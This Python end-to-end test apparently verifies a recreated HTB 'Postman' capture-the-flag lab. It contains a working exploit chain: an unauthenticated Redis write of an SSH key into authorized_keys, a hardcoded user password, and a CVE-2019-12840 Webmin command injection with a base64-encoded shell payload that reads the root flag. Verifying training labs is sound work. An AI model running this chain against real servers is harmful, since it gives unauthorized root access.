#!/usr/bin/env python3
"""External player-path E2E and business-boundary verification for HTB Postman."""

import html
import io
import json
import os
import re
import socket
import subprocess
import sys
import tempfile
import time
from pathlib import Path

import paramiko
import requests
import urllib3

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

ROOT_DIR = Path(__file__).resolve().parents[3]
MANIFEST_PATH = ROOT_DIR / "labs" / "postman" / "flags" / "manifest.json"
CHALLENGES_DIR = ROOT_DIR / "challenges"

TARGET_HOST = os.environ.get("POSTMAN_HOST", "127.0.0.1")
SSH_PORT = int(os.environ.get("POSTMAN_SSH_PORT", "22"))
HTTP_PORT = int(os.environ.get("POSTMAN_HTTP_PORT", "80"))
REDIS_PORT = int(os.environ.get("POSTMAN_REDIS_PORT", "6379"))
WEBMIN_PORT = int(os.environ.get("POSTMAN_WEBMIN_PORT", "10000"))


def check_manifest_and_challenges() -> dict[str, str]:
    manifest = json.loads(MANIFEST_PATH.read_text(encoding="utf-8"))
    flags = {item["id"]: item["value"] for item in manifest["flags"]}
    assert "user" in flags and "root" in flags, "Manifest missing user/root flags"

    user_md = (CHALLENGES_DIR / "postman-user" / "Postman 服务枚举与用户访问.md").read_text(encoding="utf-8")
    root_md = (CHALLENGES_DIR / "postman-root" / "Postman 主机权限提升.md").read_text(encoding="utf-8")

    assert f'answer: "{flags["user"]}"' in user_md, "User flag mismatch in postman-user challenge"
    assert f'answer: "{flags["user"]}"' in root_md, "User flag mismatch in postman-root challenge"
    assert f'answer: "{flags["root"]}"' in root_md, "Root flag mismatch in postman-root challenge"

    for name, text in (("postman-user", user_md), ("postman-root", root_md)):
        assert "/home/Matt/user.txt" not in text, f"{name} leaks exact user path"
        assert "computer2008" not in text, f"{name} leaks Matt password"
    print("[PASS] Manifest and Challenge quiz answers are synchronized")
    return flags


def redis_cmd(*args: str) -> str:
    payload = f"*{len(args)}\r\n".encode()
    for arg in args:
        b = arg.encode("utf-8") if isinstance(arg, str) else arg
        payload += f"${len(b)}\r\n".encode() + b + b"\r\n"
    with socket.create_connection((TARGET_HOST, REDIS_PORT), timeout=10) as sock:
        sock.sendall(payload)
        chunks = []
        sock.settimeout(2.0)
        while True:
            try:
                data = sock.recv(4096)
                if not data:
                    break
                chunks.append(data)
                if len(data) < 4096:
                    break
            except socket.timeout:
                break
        return b"".join(chunks).decode("utf-8", errors="ignore")


def check_normal_business_and_rabbitholes() -> None:
    r = requests.get(f"http://{TARGET_HOST}:{HTTP_PORT}/", timeout=10)
    assert r.status_code == 200 and "The Cyber Geek's Personal Website" in r.text

    for path in ("/images/", "/upload/", "/css/", "/js/", "/fonts/"):
        rp = requests.get(f"http://{TARGET_HOST}:{HTTP_PORT}{path}", timeout=10)
        assert rp.status_code == 200 and "Index of" in rp.text, f"Expected directory index at {path}"

    # Webmin HTTP warns to use HTTPS
    rw_http = requests.get(f"http://{TARGET_HOST}:{WEBMIN_PORT}/", timeout=10, allow_redirects=False)
    assert rw_http.status_code == 200 and "SSL" in rw_http.text

    # Webmin HTTPS banner and disabled password_change.cgi
    rw_https = requests.get(f"https://{TARGET_HOST}:{WEBMIN_PORT}/", verify=False, timeout=10)
    assert rw_https.status_code == 200
    assert "MiniServ/1.910" in rw_https.headers.get("Server", ""), (
        f"Unexpected Webmin Server header: {rw_https.headers}"
    )
    rw_pw = requests.post(
        f"https://{TARGET_HOST}:{WEBMIN_PORT}/password_change.cgi",
        headers={"Referer": f"https://{TARGET_HOST}:{WEBMIN_PORT}/"},
        verify=False,
        timeout=10,
    )
    assert "Password changing is not enabled" in rw_pw.text, (
        f"Expected password changing disabled, got: {rw_pw.text[:200]}"
    )
    print("[PASS] HTTP site, directory indexes, and Webmin 1.910 unauth checks verified")


def run_player_e2e(flags: dict[str, str]) -> None:
    # 1. Redis unauth enumeration + verify MODULE command is disabled
    assert "+PONG" in redis_cmd("PING")
    dir_resp = redis_cmd("CONFIG", "GET", "dir")
    assert "/var/lib/redis" in dir_resp, f"Unexpected redis dir: {dir_resp}"
    mod_resp = redis_cmd("MODULE", "LIST")
    assert "-ERR unknown command" in mod_resp, f"Expected MODULE command disabled, got: {mod_resp}"
    print("[PASS] Redis unauth access and MODULE command restriction verified")

    # 2. Generate ephemeral SSH keypair and write public key via Redis RDB save
    with tempfile.TemporaryDirectory() as tmpdir:
        key_path = Path(tmpdir) / "id_rsa_redis"
        subprocess.check_call(
            ["ssh-keygen", "-t", "rsa", "-b", "2048", "-N", "", "-f", str(key_path)],
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL,
            timeout=15,
        )
        pub_key = (key_path.with_suffix(".pub")).read_text(encoding="utf-8").strip()
        padded_key = f"\n\n{pub_key}\n\n"

        assert "+OK" in redis_cmd("SET", "fz_e2e_key", padded_key)
        assert "+OK" in redis_cmd("CONFIG", "SET", "dir", "./.ssh")
        assert "+OK" in redis_cmd("CONFIG", "SET", "dbfilename", "authorized_keys")
        assert "+OK" in redis_cmd("SAVE")

        # 3. SSH as redis with the written key
        client = paramiko.SSHClient()
        client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
        pkey = paramiko.RSAKey.from_private_key_file(str(key_path))
        try:
            client.connect(TARGET_HOST, port=SSH_PORT, username="redis", pkey=pkey, timeout=15, look_for_keys=False, allow_agent=False)
            _, stdout, _ = client.exec_command("id")
            assert "redis" in stdout.read().decode()

            # Verify redis cannot read Matt user.txt or root.txt
            _, stdout, _ = client.exec_command(
                "test -r /home/Matt/user.txt && echo USER_READ || echo USER_DENIED; "
                "test -r /root/root.txt && echo ROOT_READ || echo ROOT_DENIED"
            )
            bounds = stdout.read().decode()
            assert "USER_DENIED" in bounds and "ROOT_DENIED" in bounds, f"redis boundary violated: {bounds}"

            # Read /opt/id_rsa.bak and verify it's DES-EDE3-CBC encrypted RSA key
            _, stdout, _ = client.exec_command("cat /opt/id_rsa.bak")
            id_rsa_bak = stdout.read().decode()
            assert "Proc-Type: 4,ENCRYPTED" in id_rsa_bak and "DES-EDE3-CBC" in id_rsa_bak

            # Verify Matt password works to decrypt id_rsa.bak (simulating john crack)
            matt_pass = "computer2008"
            paramiko.RSAKey.from_private_key(io.StringIO(id_rsa_bak), password=matt_pass)

            # Verify DenyUsers Matt blocks direct SSH login
            matt_ssh = paramiko.SSHClient()
            matt_ssh.set_missing_host_key_policy(paramiko.AutoAddPolicy())
            matt_denied = False
            try:
                matt_ssh.connect(TARGET_HOST, port=SSH_PORT, username="Matt", password=matt_pass, timeout=10, look_for_keys=False, allow_agent=False)
            except paramiko.SSHException:
                matt_denied = True
            finally:
                matt_ssh.close()
            assert matt_denied, "Direct SSH login as Matt should be denied (DenyUsers Matt)"

            # 4. su Matt inside redis PTY session and read user.txt
            chan = client.invoke_shell()
            time.sleep(0.5)
            chan.send("su Matt -c 'cat /home/Matt/user.txt'\n")
            buf = ""
            for _ in range(20):
                time.sleep(0.3)
                if chan.recv_ready():
                    buf += chan.recv(4096).decode("utf-8", errors="ignore")
                if "Password:" in buf:
                    chan.send(f"{matt_pass}\n")
                    break
            for _ in range(20):
                time.sleep(0.3)
                if chan.recv_ready():
                    buf += chan.recv(4096).decode("utf-8", errors="ignore")
                if flags["user"] in buf:
                    break
            chan.close()
            assert flags["user"] in buf, f"User flag not retrieved via su Matt: {buf}"
            print("[PASS] Redis SSH write -> redis boundaries -> id_rsa.bak -> DenyUsers Matt -> su Matt User Flag verified")
        finally:
            try:
                client.exec_command("rm -f /var/lib/redis/.ssh/authorized_keys")
            except Exception:
                pass
            client.close()
            redis_cmd("DEL", "fz_e2e_key")
            redis_cmd("CONFIG", "SET", "dir", "/var/lib/redis")
            redis_cmd("CONFIG", "SET", "dbfilename", "dump.rdb")

    # 5. Webmin 1.910 login as Matt + CVE-2019-12840 (package-updates/update.cgi)
    sess = requests.Session()
    base = f"https://{TARGET_HOST}:{WEBMIN_PORT}"

    r_bad = sess.post(
        f"{base}/session_login.cgi",
        data={"page": "", "user": "Matt", "pass": "wrongpassword"},
        cookies={"testing": "1"},
        verify=False,
        timeout=10,
    )
    assert "sid" not in sess.cookies, "Wrong Webmin credentials should not issue sid cookie"

    r_login = sess.post(
        f"{base}/session_login.cgi",
        data={"page": "", "user": "Matt", "pass": matt_pass},
        cookies={"testing": "1"},
        verify=False,
        timeout=10,
    )
    assert r_login.status_code == 200 and "sid" in sess.cookies, "Webmin Matt login failed"

    # Missing Referer should trigger Webmin CSRF warning
    r_noref = sess.post(
        f"{base}/package-updates/update.cgi",
        data=[("u", "acl/apt"), ("u", " | id"), ("ok_top", "Update Selected Packages")],
        verify=False,
        timeout=15,
    )
    assert "unknown URL" in r_noref.text or "referrer" in r_noref.text.lower(), (
        "Expected Webmin Referer warning without Referer header"
    )

    # Exploit CVE-2019-12840 with Referer header and duplicate u params.
    # Webmin splits 'u' on '/', so encode the command to avoid literal slashes.
    import base64
    b64_cmd = base64.b64encode(b"id && cat /root/root.txt").decode("ascii")
    r_exp = sess.post(
        f"{base}/package-updates/update.cgi",
        data=[
            ("u", "acl/apt"),
            ("u", f' | sh -c "echo {b64_cmd}|base64 -d|sh"'),
            ("ok_top", "Update Selected Packages"),
        ],
        headers={"Referer": f"{base}/package-updates/?xnavigation=1"},
        verify=False,
        timeout=20,
    )
    decoded = html.unescape(r_exp.text)
    assert "uid=0(root)" in decoded, f"CVE-2019-12840 did not execute as root: {decoded[:500]}"
    assert flags["root"] in decoded, f"Root flag not returned by CVE-2019-12840: {decoded[:500]}"
    print("[PASS] Webmin 1.910 Matt login + Referer check + CVE-2019-12840 Root Flag verified")


def main() -> int:
    flags = check_manifest_and_challenges()
    check_normal_business_and_rabbitholes()
    run_player_e2e(flags)
    print("[SUCCESS] All Postman E2E checks passed!")
    return 0


if __name__ == "__main__":
    sys.exit(main())
